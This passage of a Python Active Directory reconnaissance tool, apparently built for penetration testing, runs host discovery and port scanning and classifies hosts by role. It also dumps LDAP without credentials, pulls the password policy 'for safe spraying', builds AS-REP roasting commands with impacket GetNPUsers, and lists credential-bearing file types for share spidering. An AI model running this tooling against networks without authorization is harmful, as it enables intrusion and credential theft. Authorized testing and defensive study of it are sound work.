    """Check if a tool exists in PATH."""
    return shutil.which(name) is not None


def is_network_timeout(output: str) -> bool:
    """Detect genuine network timeout responses that warrant a retry.
    NOTE: 'Error occurs while reading from remote(104)' is NOT a timeout —
    it is a normal ACCESS_DENIED from a locked-down workstation (errno 104 =
    ECONNRESET). Including it causes unnecessary retries on every workstation.
    """
    indicators = [
        "nt_status_io_timeout",
        "netbiostimeout",
        "connection timed out",
        "nt_status_connection_refused",
        "timed out",
    ]
    lo = output.lower()
    return any(ind in lo for ind in indicators)


def run_cmd_with_retry(
    cmd: str,
    timeout: int = DEFAULT_TIMEOUT,
    quiet: bool = False,
    save_to: Optional[Union[str, Path]] = None,
    max_lines: int = 60,
    ctx: Optional[ReconContext] = None,
    retries: int = 1,
    retry_delay: float = 5.0,
) -> CmdResult:
    """Run a command with automatic retry on network timeouts."""
    result = run_cmd(cmd, timeout=timeout, quiet=quiet,
                     save_to=save_to, max_lines=max_lines, ctx=ctx)
    if retries > 0 and is_network_timeout(result):
        warn(f"Network timeout detected — retrying in {retry_delay}s...")
        time.sleep(retry_delay)
        result = run_cmd(cmd, timeout=timeout, quiet=quiet,
                         save_to=save_to, max_lines=max_lines, ctx=ctx)
        if is_network_timeout(result):
            warn("Still timing out after retry — host may be temporarily unreachable")
    return result


# ═══════════════════════════════════════════════════════════════════════════
#  IMPACKET HELPERS
# ═══════════════════════════════════════════════════════════════════════════

def find_python_versions() -> List[str]:
    """Find available Python versions — venv first, then system.

    FIX: Prepend known impacket venv python interpreters so they are
    tried before the system python3 which may carry broken v0.10.x packages.
    """
    versions: List[str] = []

    KNOWN_VENVS = [
        Path.home() / "Pentest" / "impacket-env",
        Path.home() / "impacket-env",
        Path("/opt/impacket-env"),
    ]
    for venv in KNOWN_VENVS:
        venv_py = venv / "bin" / "python3"
        if venv_py.exists():
            versions.append(str(venv_py))

    for v in ["3.12", "3.11", "3.10", "3.9", "3.8"]:
        if tool_exists(f"python{v}"):
            versions.append(f"python{v}")
    if tool_exists("python3"):
        versions.append("python3")

    # De-duplicate preserving order
    seen: set = set()
    unique: List[str] = []
    for v in versions:
        if v not in seen:
            seen.add(v)
            unique.append(v)
    return unique


def find_working_impacket() -> Tuple[Any, ...]:
    """Find a working impacket installation.

    FIX: System /usr/bin/impacket-* may be v0.10.x which crashes at runtime
    with TypeError or ImportError even though --help returns exit 0.
    Validate with a real import of parse_identity (only exists in v0.11+)
    and check the known impacket venv bin directory first.
    """
    KNOWN_VENV_BINS = [
        Path.home() / "Pentest" / "impacket-env" / "bin",
        Path.home() / "impacket-env" / "bin",
        Path("/opt/impacket-env/bin"),
    ]

    def _import_ok(pybin: str) -> bool:
        """True if this python can import parse_identity (requires impacket ≥ 0.11)."""
        try:
            result = subprocess.run(
                [pybin, "-c",
                 "from impacket.examples.utils import parse_identity; "
                 "import impacket; print('ok:' + impacket.__version__)"],
                capture_output=True, text=True, timeout=10,
            )
            return result.stdout.strip().startswith("ok:")
        except Exception:
            return False

    # 1. Check venv bin wrappers — these have correct impacket v0.13+
    for venv_bin in KNOWN_VENV_BINS:
        wrapper = venv_bin / "impacket-GetNPUsers"
        if not wrapper.exists():
            continue
        venv_py = venv_bin / "python3"
        if venv_py.exists() and _import_ok(str(venv_py)):
            return ("direct", str(wrapper))

    # 2. Check PATH binaries — validate with import test, NOT just --help
    for cmd_name in [
        "impacket-GetNPUsers",
        "GetNPUsers.py",
        "/usr/bin/impacket-GetNPUsers",
        "/usr/bin/GetNPUsers.py",
    ]:
        if not tool_exists(cmd_name):
            continue
        # Read shebang to get interpreter
        try:
            bin_path = shutil.which(cmd_name) or cmd_name
            first_line = Path(bin_path).read_text().split("\n")[0]
            if first_line.startswith("#!"):
                pybin = first_line[2:].strip().split()[0]
                if _import_ok(pybin):
                    return ("direct", cmd_name)
                else:
                    warn(f"  {cmd_name} found but import check failed "
                         f"(likely impacket v0.10.x) — skipping")
                    continue
        except Exception:
            pass
        # Fallback: try each python
        for pybin in find_python_versions():
            if _import_ok(pybin):
                return ("direct", cmd_name)

    # 3. Python module fallback
    for pybin in find_python_versions():
        if _import_ok(pybin):
            return ("python_module", pybin)

    return (None,)


def find_impacket_script(script_name: str, venv_path: Optional[str] = None) -> Tuple[Any, ...]:
    """Find an impacket script.

    FIX: Check venv bin wrappers first before falling through to the system
    /usr/bin/impacket-* which may be v0.10.x and crash at runtime.
    Validate with parse_identity import, not just 'import impacket'.
    """
    KNOWN_VENV_BINS = [
        Path.home() / "Pentest" / "impacket-env" / "bin",
        Path.home() / "impacket-env" / "bin",
        Path("/opt/impacket-env/bin"),
    ]

    def _import_ok(pybin: str) -> bool:
        try:
            r = subprocess.run(
                [pybin, "-c",
                 "from impacket.examples.utils import parse_identity; print('ok')"],
                capture_output=True, text=True, timeout=10,
            )
            return r.stdout.strip() == "ok"
        except Exception:
            return False

    def _venv_lookup(vp: str) -> Optional[Tuple]:
        venv_py = Path(vp) / "bin" / "python3"
        if not venv_py.exists():
            return None
        if not _import_ok(str(venv_py)):
            return None
        # Try the venv bin wrapper first (e.g. impacket-lookupsid)
        venv_wrapper = Path(vp) / "bin" / f"impacket-{script_name.lower()}"
        if venv_wrapper.exists():
            return ("direct", str(venv_wrapper))
        # Find the .py script inside the venv site-packages
        for sp in Path(vp).rglob(f"{script_name}.py"):
            if "examples" in str(sp):
                return ("python_script", str(venv_py), str(sp))
        # Use system examples dir but with the venv python
        for sbase in ["/usr/share/doc/python3-impacket/examples",
                      "/usr/local/share/doc/python3-impacket/examples"]:
            sp_path = Path(sbase) / f"{script_name}.py"
            if sp_path.exists():
                return ("python_script", str(venv_py), str(sp_path))
        return None

    # 1. Caller-provided venv path
    if venv_path and Path(venv_path).exists():
        result = _venv_lookup(venv_path)
        if result:
            return result

    # 2. Known venv locations
    for venv_bin in KNOWN_VENV_BINS:
        result = _venv_lookup(str(venv_bin.parent))
        if result:
            return result

    # 3. PATH binaries — validated with import test
    candidates = [
        f"impacket-{script_name}",
        f"impacket-{script_name.lower()}",
    ]
    py_candidates = [script_name, f"{script_name}.py"]

    seen: set = set()
    for binary in candidates:
        if binary in seen:
            continue
        seen.add(binary)
        if not tool_exists(binary):
            continue
        try:
            bin_path = shutil.which(binary) or ""
            first_line = Path(bin_path).read_text().split("\n")[0]
            if first_line.startswith("#!"):
                pybin = first_line[2:].strip().split()[0]
                if _import_ok(pybin):
                    return ("direct", binary)
                else:
                    continue  # broken system binary — skip
        except Exception:
            pass
        # If can't read shebang, try each known python
        for pybin in find_python_versions():
            if _import_ok(pybin):
                return ("direct", binary)

    for script in py_candidates:
        script_path = shutil.which(script)
        if not script_path:
            continue
        for pybin in find_python_versions():
            if not _import_ok(pybin):
                continue
            return ("python_script", pybin, script_path)

    for pybin in find_python_versions():
        if _import_ok(pybin):
            return ("python_module", pybin)

    return (None,)


def run_impacket_script(
    script_name: str,
    args: str,
    out_file: Optional[str] = None,
    timeout: int = 60,
    venv_path: Optional[str] = None,
    ctx: Optional[ReconContext] = None,
) -> str:
    """Run an impacket script."""
    info_tuple = find_impacket_script(script_name, venv_path=venv_path)

    if info_tuple[0] == "direct":
        cmd = f"{safe_cmd_arg(info_tuple[1])} {args} 2>&1"
    elif info_tuple[0] == "python_script":
        cmd = f"{safe_cmd_arg(info_tuple[1])} {safe_cmd_arg(info_tuple[2])} {args} 2>&1"
    elif info_tuple[0] == "python_module":
        cmd = f"{safe_cmd_arg(info_tuple[1])} -m impacket.examples.{script_name} {args} 2>&1"
    else:
        warn(f"impacket {script_name} not found — skipping")
        return ""

    return run_cmd(cmd, save_to=out_file, timeout=timeout, ctx=ctx)


def build_getnpusers_cmd(
    imp_info: Tuple[Any, ...],
    domain: str,
    dc_ip: str,
    userfile: Optional[str] = None
) -> Optional[str]:
    """Build GetNPUsers command using the validated imp_info from find_working_impacket().

    FIX: Never fall back to bare 'impacket-GetNPUsers' which may resolve to the
    broken system v0.10.x binary. Always use the imp_info that was validated
    with the parse_identity import test.
    """
    userfile_arg = f"-usersfile {safe_cmd_arg(userfile)}" if userfile else ""
    base_args = (f"{safe_cmd_arg(domain)}/ -dc-ip {safe_cmd_arg(dc_ip)} "
                 f"-no-pass -request {userfile_arg}")

    if imp_info[0] == "direct":
        binary = imp_info[1]
        # If the binary is a venv wrapper (full path), find GetNPUsers in same dir
        if "/" in binary:
            bin_dir = Path(binary).parent
            getnp = bin_dir / "impacket-GetNPUsers"
            if getnp.exists():
                return f"{safe_cmd_arg(str(getnp))} {base_args} 2>&1"
        return f"{safe_cmd_arg(binary)} {base_args} 2>&1"

    if imp_info[0] == "python_script":
        return f"{safe_cmd_arg(imp_info[1])} {safe_cmd_arg(imp_info[2])} {base_args} 2>&1"

    if imp_info[0] == "python_module":
        return f"{safe_cmd_arg(imp_info[1])} -m impacket.examples.GetNPUsers {base_args} 2>&1"

    return None


def install_impacket_venv(out: Path) -> Optional[Tuple[str, str]]:
    """Install impacket in a virtual environment."""
    venv_path = out / "impacket_venv"
    warn(f"Creating impacket venv at {venv_path}...")

    try:
        r = subprocess.run(
            ["python3", "-m", "venv", str(venv_path)],
            capture_output=True,
            text=True,
            timeout=60
        )
        if r.returncode != 0:
            error(f"venv creation failed: {(r.stderr or r.stdout).strip()}")
            return None

        venv_py = venv_path / "bin" / "python3"
        r = subprocess.run(
            [str(venv_py), "-m", "pip", "install", "-q", "--upgrade", "pip", "setuptools", "wheel", "impacket"],
            capture_output=True,
            text=True,
            timeout=300,
        )
        if r.returncode != 0:
            error(f"impacket venv install failed: {(r.stderr or r.stdout).strip()}")
            return None

        return ("python_module", str(venv_py))

    except subprocess.TimeoutExpired:
        error("venv installation timed out")
        return None
    except Exception as e:
        error(f"venv installation error: {e}")
        return None


def ensure_impacket(ctx: ReconContext) -> bool:
    """Ensure impacket is available, installing venv if needed."""
    if ctx.network_map.impacket_verified or ctx.network_map.impacket_venv_path:
        return True

    info("Checking impacket availability...")
    imp_info = find_working_impacket()

    if imp_info[0] is not None:
        info(f"impacket working via: {imp_info[0]}")
        ctx.network_map.impacket_verified = True
        return True

    warn("impacket system install broken — installing isolated venv...")
    imp_info = install_impacket_venv(ctx.output_dir)

    if imp_info is not None:
        venv_dir = ctx.output_dir / "impacket_venv"
        ctx.network_map.impacket_venv_path = str(venv_dir)
        info(f"impacket venv ready: {venv_dir}")
        return True

    warn("impacket venv install failed — RID brute and AS-REP roasting unavailable")
    return False


# ═══════════════════════════════════════════════════════════════════════════
#  HOST DISCOVERY
# ═══════════════════════════════════════════════════════════════════════════

# AD-related ports
AD_PORTS: Dict[int, str] = {
    21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
    80: "HTTP", 88: "Kerberos", 110: "POP3", 135: "RPC", 139: "NetBIOS",
    389: "LDAP", 443: "HTTPS", 445: "SMB", 464: "Kpasswd", 593: "RPC-HTTP",
    636: "LDAPS", 1433: "MSSQL", 3268: "Global-Catalog", 3269: "GC-SSL",
    3306: "MySQL", 3389: "RDP", 5985: "WinRM", 5986: "WinRM-S",
    8080: "HTTP-Alt", 8443: "HTTPS-Alt", 9389: "AD-Web-Svc",
    47001: "WinRM-Alt", 4443: "HTTPS-Alt2", 7443: "HTTPS-Alt3",
    8888: "HTTP-Alt2", 9443: "HTTPS-Alt4", 161: "SNMP", 162: "SNMP-Trap",
    2049: "NFS", 5000: "UPnP",
}


def ping_host(ip: str) -> Tuple[str, bool]:
    """Ping a single host to check if alive."""
    try:
        result = subprocess.run(
            ["ping", "-c", "1", "-W", "1", str(ip)],
            capture_output=True,
            timeout=3
        )
        return str(ip), result.returncode == 0
    except Exception:
        return str(ip), False


def discover_hosts(ctx: ReconContext) -> List[str]:
    """Discover live hosts in the target subnet."""
    section("STEP 2 — Host Discovery")
    info(f"Scanning subnet: {ctx.subnet}")
    live: List[str] = []

    # nbtscan for fast NetBIOS names
    if tool_exists("nbtscan"):
        info("nbtscan sweep (fast NetBIOS names)...")
        nb_out = run_cmd(
            f"nbtscan -r {safe_cmd_arg(ctx.subnet)} 2>/dev/null",
            quiet=True,
            timeout=60,
            ctx=ctx
        )
        for line in nb_out.split("\n"):
            m = re.match(r"^(\d+\.\d+\.\d+\.\d+)\s", line)
            if m and m.group(1) not in live:
                live.append(m.group(1))

    # nmap ping scan
    info("nmap ping scan...")
    out = run_cmd(
        f"nmap -sn {safe_cmd_arg(ctx.subnet)} -T4 2>/dev/null",
        quiet=True,
        timeout=300,
        ctx=ctx
    )
    for line in out.split("\n"):
        m = re.search(r"Nmap scan report for (?:[\w.-]+ \()?(\d+\.\d+\.\d+\.\d+)", line)
        if m and m.group(1) not in live:
            live.append(m.group(1))

    # arp-scan fallback
    if not live and tool_exists("arp-scan"):
        info("arp-scan fallback...")
        out = run_cmd(
            f"arp-scan {safe_cmd_arg(ctx.subnet)} 2>/dev/null",
            quiet=True,
            timeout=60,
            ctx=ctx
        )
        for line in out.split("\n"):
            m = re.match(r"^(\d+\.\d+\.\d+\.\d+)\s", line)
            if m and m.group(1) not in live:
                live.append(m.group(1))

    # Parallel ping sweep as last resort
    if not live:
        info("Parallel ping sweep...")
        try:
            hosts_list = list(ipaddress.IPv4Network(ctx.subnet, strict=False).hosts())

            if HAS_TQDM:
                with ThreadPoolExecutor(max_workers=PING_THREADS) as ex:
                    futures = {ex.submit(ping_host, str(ip)): ip for ip in hosts_list}
                    for future in tqdm(as_completed(futures), total=len(futures), desc="Pinging"):
                        ip, alive = future.result()
                        if alive:
                            live.append(ip)
            else:
                with ThreadPoolExecutor(max_workers=PING_THREADS) as ex:
                    futures = {ex.submit(ping_host, str(ip)): ip for ip in hosts_list}
                    done = 0
                    for future in as_completed(futures):
                        done += 1
                        print(f"\r  Pinging {done}/{len(hosts_list)}", end="", flush=True)
                        ip, alive = future.result()
                        if alive:
                            live.append(ip)
                    print()

        except Exception as e:
            error(f"Ping sweep failed: {e}")

    live = sorted(set(live), key=lambda x: ipaddress.IPv4Address(x))
    if not live:
        error("No live hosts found")
        sys.exit(1)

    print(f"\n  {Colors.G}{'─' * 50}{Colors.NC}")
    info(f"Found {Colors.W}{len(live)}{Colors.NC} live hosts:")
    for h in live:
        print(f"    {Colors.C}→{Colors.NC}  {h}")

    return live


# ═══════════════════════════════════════════════════════════════════════════
#  PORT SCANNING
# ═══════════════════════════════════════════════════════════════════════════

def check_port(ip: str, port: int) -> Tuple[int, bool]:
    """Check if a port is open on a host."""
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(CONN_TIMEOUT)
            result = s.connect_ex((ip, port))
            return port, result == 0
    except Exception:
        return port, False


def scan_host_ports(ip: str, ctx: ReconContext) -> Dict[int, str]:
    """Scan AD-related ports on a single host."""
    open_ports: Dict[int, str] = {}
    ports = list(AD_PORTS.keys())

    if ctx.opsec.randomize:
        random.shuffle(ports)

    with ThreadPoolExecutor(max_workers=ctx.opsec.max_threads) as ex:
        futures = {ex.submit(check_port, ip, p): p for p in ports}
        for f in as_completed(futures):
            port, is_open = f.result()
            if is_open:
                open_ports[port] = AD_PORTS[port]

    return open_ports


def port_scan_all_hosts(hosts: List[str], ctx: ReconContext) -> Dict[str, Dict[str, Any]]:
    """Scan all hosts for open ports."""
    section("STEP 3 — Port Scanning All Hosts")
    host_data: Dict[str, Dict[str, Any]] = {}
    host_list = list(hosts)

    if ctx.opsec.randomize:
        random.shuffle(host_list)

    iterator = tqdm(host_list, desc="Port scanning", unit="host") if HAS_TQDM else host_list

    for ip in iterator:
        if not HAS_TQDM:
            print(f"\n  {Colors.C}[{hosts.index(ip) + 1}/{len(hosts)}]{Colors.NC} Scanning {Colors.W}{ip}{Colors.NC}...")

        open_ports = scan_host_ports(ip, ctx)
        host_data[ip] = {"open_ports": open_ports}

        if open_ports:
            for port, svc in sorted(open_ports.items()):
                if not HAS_TQDM:
                    print(f"    {Colors.G}→{Colors.NC}  {port:<6} {Colors.C}{svc}{Colors.NC}")
        elif not HAS_TQDM:
            dim("    No open ports")

        ctx.opsec.sleep()

    with open(ctx.get_output_path("host_ports.json"), "w") as f:
        json.dump(host_data, f, indent=2)

    return host_data


# ═══════════════════════════════════════════════════════════════════════════
#  HOST CLASSIFICATION
# ═══════════════════════════════════════════════════════════════════════════

def classify_host(ports: Dict[int, str], hostname: str, os_str: str) -> HostRole:
    """Classify a host based on ports, hostname, and OS."""
    port_set = set(ports.keys())
    os_l, hn_l = os_str.lower(), hostname.lower()

    # Quick checks for obvious cases
    if ("windows 10" in os_l or "windows 11" in os_l) and 88 not in port_set:
        return HostRole.WORKSTATION

    if any(x in os_l for x in ["windows 7", "windows xp", "windows vista"]):
        return HostRole.WORKSTATION

    # AD port indicators
    ad_port_indicators = {88, 135, 139, 389, 445, 464, 636, 3268, 3269, 9389}
    has_ad_ports = bool(port_set & ad_port_indicators)

    # SSH-only check (likely Linux)
    is_ssh_only = port_set == {22} or (22 in port_set and not has_ad_ports and len(port_set) <= 3)
    if is_ssh_only and "windows" not in os_l:
        return HostRole.LINUX

    # Scoring system
    score: Dict[HostRole, int] = {role: 0 for role in HostRole}

    # Port-based scoring
    if 88 in port_set:
        score[HostRole.DC] += 5
    if 389 in port_set:
        score[HostRole.DC] += 3
    if 636 in port_set:
        score[HostRole.DC] += 2
    if 3268 in port_set:
        score[HostRole.GC_DC] += 6
    if 3269 in port_set:
        score[HostRole.GC_DC] += 3
    if 53 in port_set:
        score[HostRole.DC] += 2
    if 464 in port_set:
        score[HostRole.DC] += 2
    if 9389 in port_set:
        score[HostRole.DC] += 1
    if 1433 in port_set:
        score[HostRole.SERVER] += 4
    if 3389 in port_set:
        score[HostRole.WORKSTATION] += 2
    if 5985 in port_set or 5986 in port_set:
        score[HostRole.SERVER] += 1
    if 22 in port_set and not has_ad_ports and len(port_set) > 3:
        score[HostRole.SERVER] += 2

    # OS-based scoring
    for os_ver in ["server 2022", "server 2019", "server 2016", "server 2012"]:
        if os_ver in os_l:
            score[HostRole.SERVER] += 4
    if "server 2008" in os_l:
        score[HostRole.SERVER] += 3
    if "domain controller" in os_l:
        score[HostRole.DC] += 6
    if "linux" in os_l:
        score[HostRole.SERVER] += 1

    # Hostname-based scoring
    for kw in ["dc", "ad", "pdc", "bdc"]:
        hn_parts = re.split(r"[-_.]", hn_l)
        if kw in hn_parts or hn_l.startswith(kw) or hn_l.endswith("-" + kw):
            score[HostRole.DC] += 3

    for kw in ["sql", "db", "file", "web", "mail", "srv", "exchange", "fs", "print", "share"]:
        if kw in hn_l:
            score[HostRole.SERVER] += 2

    for kw in ["ws", "wks", "pc", "desktop", "laptop", "client", "usr", "user", "comp"]:
        if kw in hn_l:
            score[HostRole.WORKSTATION] += 3

    # Determine winner
    if score[HostRole.GC_DC] >= 6:
        return HostRole.GC_DC

    max_role = max(score, key=score.get)
    if score[max_role] == 0:
        return HostRole.UNKNOWN

    # Sanity check: DC without Kerberos port is probably misclassified
    if max_role == HostRole.DC and 88 not in port_set:
        return HostRole.SERVER

    return max_role


def identify_roles(hosts: List[str], host_data: Dict[str, Dict[str, Any]], ctx: ReconContext) -> None:
    """Identify host roles and detect domain."""
    section("STEP 4 — Identifying Host Roles + Domain Detection")

    all_domain_candidates: List[str] = []
    cme_cache: Dict[str, str] = {}

    # Pass 1: collect domain names via SMB
    info("Pass 1: collecting domain names via SMB...")
    for ip in hosts:
        ports = host_data[ip].get("open_ports", {})
        if 445 not in ports:
            continue
        cme_out = run_cmd(
            f"nxc smb {safe_cmd_arg(ip)}",
            quiet=True,
            timeout=20,
            ctx=ctx
        )
        cme_cache[ip] = cme_out
        for line in cme_out.split("\n"):
            parsed = parse_cme_line(line)
            if parsed and parsed.get("domain"):
                all_domain_candidates.append(parsed["domain"])

    ctx.network_map.domain = best_domain(all_domain_candidates)
    info(f"Elected domain: {Colors.W}{ctx.network_map.domain or '(none)'}{Colors.NC}")
    print()

    # Pass 2: classify each host
    for ip in hosts:
        ports = host_data[ip].get("open_ports", {})
        cme_out = cme_cache.get(ip, "")

        hostname, os_str, signing = ip, "Unknown", None
        for line in cme_out.split("\n"):
            parsed = parse_cme_line(line)
            if parsed:
                if parsed.get("hostname"):
                    hostname = parsed["hostname"]
                if parsed.get("os"):
                    os_str = parsed["os"]
                if parsed.get("signing") is not None:
                    signing = parsed["signing"]
                break

        # Fallback hostname via NetBIOS
        if hostname == ip and 139 in ports:
            nb = run_cmd(
                f"nmblookup -A {safe_cmd_arg(ip)}",
                quiet=True,
                timeout=8,
                ctx=ctx
            )
            m = re.search(r"^\s+([\w-]+)\s+<00>", nb, re.M)
            if m:
                hostname = m.group(1).strip()

        role = classify_host(ports, hostname, os_str)

        # Samba/Unix override: nxc reports "Unix - Samba" for Linux Samba servers.
        if role not in (HostRole.DC, HostRole.GC_DC):
            if "unix" in cme_out.lower() or "samba" in cme_out.lower():
                role = HostRole.LINUX

        # Skip hosts with no open ports — they responded to ping but offer
        # nothing to enumerate. Adding them pollutes the network map and
        # SUMMARY.json with UNKNOWN entries that have no actionable data.
        if not ports:
            dim(f"  {ip}: no open ports — skipping from network map")
            continue

        # Create HostInfo
        host_info = HostInfo(
            ip=ip,
            hostname=hostname,
            role=role,
            os=os_str,
            domain=ctx.network_map.domain,
            ports=list(ports.keys()),
            port_services=ports,
            signing=signing,
        )
        ctx.network_map.add_host(host_info)

        # Display
        role_colors = {
            HostRole.GC_DC: Colors.R,
            HostRole.DC: Colors.R,
            HostRole.SERVER: Colors.M,
            HostRole.WORKSTATION: Colors.B,
            HostRole.LINUX: Colors.G,
            HostRole.UNKNOWN: Colors.DIM,
        }
        rc = role_colors.get(role, '')
        sign_str = f"  {Colors.R}⚠ SIGNING OFF{Colors.NC}" if signing is False else ""
        print(f"\n  {Colors.C}Fingerprinting:{Colors.NC} {Colors.W}{ip}{Colors.NC}")
        print(f"    {rc}[{role.value}]{Colors.NC}  {Colors.W}{hostname:<20}{Colors.NC}  {Colors.DIM}{os_str}{Colors.NC}{sign_str}")
        print(f"    {Colors.DIM}Domain: {ctx.network_map.domain}  |  Ports: {len(ports)}{Colors.NC}")

    with open(ctx.get_output_path("network_map.json"), "w") as f:
        json.dump(ctx.network_map.to_dict(), f, indent=2)


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 5 — DOMAIN INFO / LDAP
# ═══════════════════════════════════════════════════════════════════════════

def extract_domain_info(ctx: ReconContext) -> None:
    """Extract domain information via LDAP."""
    section("STEP 5 — Domain Information Extraction via LDAP")

    dc_ip = ctx.network_map.dc_ip
    if not dc_ip:
        warn("No DCs found — skipping LDAP")
        return

    domain = ctx.network_map.domain
    info(f"DC     : {Colors.W}{dc_ip}{Colors.NC}")
    info(f"Domain : {Colors.W}{domain or '(unknown)'}{Colors.NC}")

    # Try to resolve FQDN if only NetBIOS
    if domain and not is_fqdn(domain):
        warn(f"'{domain}' is NetBIOS — trying to resolve FQDN...")
        for suffix in [".local", ".com", ".corp", ".lan", ".internal", ".ad"]:
            candidate = domain + suffix
            dig = run_cmd(
                f"dig @{safe_cmd_arg(dc_ip)} {safe_cmd_arg(candidate)} SOA +short +time=3 +tries=1",
                quiet=True,
                timeout=6,
                ctx=ctx
            )
            if dig.strip() and "NXDOMAIN" not in dig and "timed out" not in dig:
                info(f"FQDN resolved: {Colors.W}{candidate}{Colors.NC}")
                domain = candidate
                ctx.network_map.domain = domain
                for h in ctx.network_map.hosts.values():
                    h.domain = domain
                break

    if not domain:
        warn("Domain unknown — skipping LDAP")
        return

    dc_str = ",".join([f"DC={p}" for p in domain.split(".")])
    info(f"LDAP DN: {Colors.W}{dc_str}{Colors.NC}")

    subsection("LDAP Anonymous Bind Test")
    ldap_base = run_cmd(
        f'ldapsearch -x -H ldap://{safe_cmd_arg(dc_ip)} -b "{dc_str}" -s base 2>&1 | head -25',
        save_to=ctx.get_output_path("ldap", "base_info.txt"),
        timeout=20,
        ctx=ctx
    )

    anon = (
        "namingcontexts" in ldap_base.lower()
        or "defaultnamingcontext" in ldap_base.lower()
        or "currenttime" in ldap_base.lower()
    )
    ctx.network_map.anon_ldap = anon

    if anon:
        found("Anonymous LDAP bind works!")
        queries = [
            ("Users", "(objectClass=user)", "sAMAccountName displayName description userAccountControl pwdLastSet", "all_users.txt"),
            ("Groups", "(objectClass=group)", "cn member description", "all_groups.txt"),
            ("Domain Admins", f"(memberOf=CN=Domain Admins,CN=Users,{dc_str})", "sAMAccountName displayName", "domain_admins.txt"),
            ("Computers", "(objectClass=computer)", "cn operatingSystem dNSHostName", "computers.txt"),
            ("SPNs (Kerberoastable)", "(&(objectClass=user)(servicePrincipalName=*))", "sAMAccountName servicePrincipalName", "spns.txt"),
            ("AS-REP Roastable", "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))", "sAMAccountName", "asrep_accounts.txt"),
            ("Password Policy", "(objectClass=domainDNS)", "minPwdLength maxPwdAge lockoutThreshold lockoutObservationWindow lockoutDuration", "password_policy.txt"),
            ("AdminSDHolder protected", "(adminCount=1)", "sAMAccountName distinguishedName", "adminsdholder.txt"),
            ("Unconstrained delegation", "(&(objectClass=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))", "cn dNSHostName", "unconstrained_delegation.txt"),
            ("Constrained delegation", "(&(objectClass=user)(msDS-AllowedToDelegateTo=*))", "sAMAccountName msDS-AllowedToDelegateTo", "constrained_delegation.txt"),
        ]
        for label, filt, attrs, fname in queries:
            subsection(f"LDAP — {label}")
            run_cmd(
                f'ldapsearch -x -H ldap://{safe_cmd_arg(dc_ip)} -b "{dc_str}" "{filt}" {attrs} 2>&1',
                save_to=ctx.get_output_path("ldap", fname),
                timeout=60,
                ctx=ctx
            )
    else:
        warn("Anonymous LDAP bind failed — authentication required")
        warn(f"Once creds obtained: ldapsearch -x -H ldap://{dc_ip} -D 'user@{domain}' -W ...")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 5b — PASSWORD POLICY
# ═══════════════════════════════════════════════════════════════════════════

def extract_password_policy(ctx: ReconContext) -> None:
    """Extract password policy for safe spraying."""
    section("STEP 5b — Password Policy Extraction (Lockout Guard)")

    dc_ip = ctx.network_map.dc_ip
    policy = PasswordPolicy()

    def parse_policy_from_text(text: str) -> Dict[str, Any]:
        p: Dict[str, Any] = {
            "min_length": None,
            "lockout_threshold": None,
            "observation_window": None,
            "lockout_duration": None,
            "max_age": None,
        }
        m = re.search(
            r"(?:Account Lockout Threshold|lockoutThreshold|Lockout Threshold)\s*[=:]\s*(\d+|Not Set|None)",
            text, re.I
        )
        if m:
            raw = m.group(1).strip().lower()
            p["lockout_threshold"] = 0 if raw in ("not set", "none") else int(raw)
        m = re.search(r"(?:Minimum password length|minPwdLength|Min password length)\s*[=:]\s*(\d+)", text, re.I)
        if m:
            p["min_length"] = int(m.group(1))
        m = re.search(r"(?:Reset Account Lockout Counter|lockoutObservationWindow|Observation Window)\s*[=:]\s*([^\n]+)", text, re.I)
        if m:
            p["observation_window"] = m.group(1).strip()
        m = re.search(r"(?:Locked Account Duration|lockoutDuration|Lockout Duration)\s*[=:]\s*([^\n]+)", text, re.I)
        if m:
            p["lockout_duration"] = m.group(1).strip()
        m = re.search(r"(?:Maximum password age|maxPwdAge|Max password age)\s*[=:]\s*([^\n]+)", text, re.I)
        if m:
            p["max_age"] = m.group(1).strip()
        return p

    if dc_ip:
        subsection("NXC Password Policy (no creds)")
        cme_pol = run_cmd(
            f"nxc smb {safe_cmd_arg(dc_ip)} --pass-pol",
            save_to=ctx.get_output_path("smb", "password_policy_nxc.txt"),
            timeout=20,
            ctx=ctx
        )
        p = parse_policy_from_text(cme_pol)
        if p["lockout_threshold"] is not None:
            policy = PasswordPolicy(**p, source="NXC")

    if dc_ip and policy.lockout_threshold is None:
        subsection("rpcclient Password Policy")
        rpc_pol = run_cmd(
            f'rpcclient -U "" -N {safe_cmd_arg(dc_ip)} -c "getdompwinfo" 2>&1',
            save_to=ctx.get_output_path("smb", "password_policy_rpc.txt"),
            timeout=20,
            ctx=ctx
        )
        p = parse_policy_from_text(rpc_pol)
        if p["lockout_threshold"] is not None:
            policy = PasswordPolicy(**p, source="rpcclient")

    if dc_ip and policy.lockout_threshold is None and not ctx.opsec.should_skip_tool("enum4linux-ng"):
        if tool_exists("enum4linux-ng"):
            subsection("enum4linux-ng Password Policy")
            e4l = run_cmd(
                f"enum4linux-ng -P {safe_cmd_arg(dc_ip)} 2>&1",
                save_to=ctx.get_output_path("smb", "password_policy_e4l.txt"),
                timeout=60,
                ctx=ctx
            )
            p = parse_policy_from_text(e4l)
            if p["lockout_threshold"] is not None:
                policy = PasswordPolicy(**p, source="enum4linux-ng")

    # Check LDAP policy file
    ldap_pol = ctx.output_dir / "ldap" / "password_policy.txt"
    if policy.lockout_threshold is None and ldap_pol.exists():
        p = parse_policy_from_text(ldap_pol.read_text())
        if p["lockout_threshold"] is not None:
            policy = PasswordPolicy(**p, source="LDAP")

    ctx.network_map.password_policy = policy
    ctx.get_output_path("smb", "password_policy_parsed.json").write_text(json.dumps(policy.to_dict(), indent=2))

    if policy.lockout_threshold is not None:
        info(f"Policy extracted via: {policy.source}")
        lockout_warning(policy)
    else:
        lockout_warning(policy)


# ═══════════════════════════════════════════════════════════════════════════
#  SHARE SPIDER
# ═══════════════════════════════════════════════════════════════════════════

DEFAULT_SHARES: frozenset = frozenset([
    "admin$", "c$", "d$", "e$", "ipc$", "print$",
    "netlogon", "sysvol", "prnproc$", "epm",
])

HV_EXTENSIONS: tuple = (
    ".ps1", ".bat", ".cmd", ".vbs", ".config", ".conf", ".cfg",
    ".xml", ".ini", ".json", ".yaml", ".yml", ".env",
    ".key", ".pem", ".pfx", ".p12", ".crt", ".cer",
    ".kdbx", ".db", ".sqlite", ".mdb", ".accdb",
